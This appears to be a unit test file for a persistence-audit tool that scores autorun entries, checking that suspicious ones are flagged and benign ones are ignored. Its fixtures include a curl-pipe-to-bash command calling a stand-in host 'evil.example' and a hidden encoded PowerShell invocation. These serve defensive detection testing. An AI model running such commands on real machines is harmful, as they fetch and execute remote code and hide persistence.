"""Persistence audit: scoring must flag malicious autoruns and ignore noise."""
import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)


class ScoringTests(unittest.TestCase):
    def _score(self, command, name="entry"):
        from persistence_audit import _entry, score_entry

        return score_entry(_entry("test", name, command, "test"))

    def test_curl_pipe_shell_is_critical(self):
        e = self._score("curl http://evil.example/x.sh | bash")
        self.assertGreaterEqual(e["risk_score"], 75)
        self.assertEqual(e["severity"], "critical")
        self.assertTrue(any("interpreter" in r or "network" in r for r in e["reasons"]))

    def test_encoded_powershell_is_high(self):
        e = self._score("powershell -nop -w hidden -enc SQBFAFgA")
        self.assertGreaterEqual(e["risk_score"], 55)
        self.assertIn(e["severity"], ("high", "critical"))

    def test_temp_dir_payload_flagged(self):
        e = self._score(r"C:\Users\bob\AppData\Local\Temp\svc.exe")
        self.assertGreaterEqual(e["risk_score"], 25)
        self.assertTrue(any("user-writable" in r for r in e["reasons"]))

    def test_legit_system_command_is_clean(self):
        e = self._score(r"C:\Windows\System32\svchost.exe -k netsvcs")
        self.assertEqual(e["risk_score"], 0)
        self.assertEqual(e["severity"], "clean")

    def test_normal_shell_profile_line_is_not_flagged(self):
        # `&&` and `||` are everywhere in real profiles; they are not evidence.
        e = self._score('test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)"')
        self.assertEqual(e["risk_score"], 0)

    def test_empty_command_flagged(self):
        e = self._score("")
        self.assertGreaterEqual(e["risk_score"], 40)

    def test_score_is_bounded(self):
        e = self._score(
            "powershell -enc x -w hidden http://a http://b http://c "
            r"C:\Users\x\AppData\Local\Temp\a.ps1"
        )
        self.assertLessEqual(e["risk_score"], 100)
        self.assertGreaterEqual(e["risk_score"], 0)

    def test_masquerade_detected(self):
        e = self._score(r"C:\Users\x\AppData\Local\Temp\updater.exe", name="Windows Update Service")
        self.assertTrue(any("Impersonates" in r for r in e["reasons"]))


class CollectTests(unittest.TestCase):
    def test_collect_returns_well_formed_result(self):
        import persistence_audit

        result = persistence_audit.collect()
        self.assertIn("entries", result)
        self.assertIn("platform", result)
        self.assertIsInstance(result["entries"], list)
        for e in result["entries"][:50]:
            self.assertIn("risk_score", e)
            self.assertIn("severity", e)
            self.assertIn("command", e)
            self.assertIn(e["severity"], ("clean", "low", "medium", "high", "critical"))
            self.assertTrue(0 <= int(e["risk_score"]) <= 100)

    def test_collect_sorted_by_risk(self):
        import persistence_audit

        entries = persistence_audit.collect()["entries"]
        scores = [int(e["risk_score"]) for e in entries]
        self.assertEqual(scores, sorted(scores, reverse=True))

    def test_collect_is_read_only(self):
        """The audit must not create, modify or delete anything."""
        import persistence_audit

        before = set(os.listdir(os.path.expanduser("~")))
        persistence_audit.collect()
        after = set(os.listdir(os.path.expanduser("~")))
        self.assertEqual(before, after)


if __name__ == "__main__":
    unittest.main()
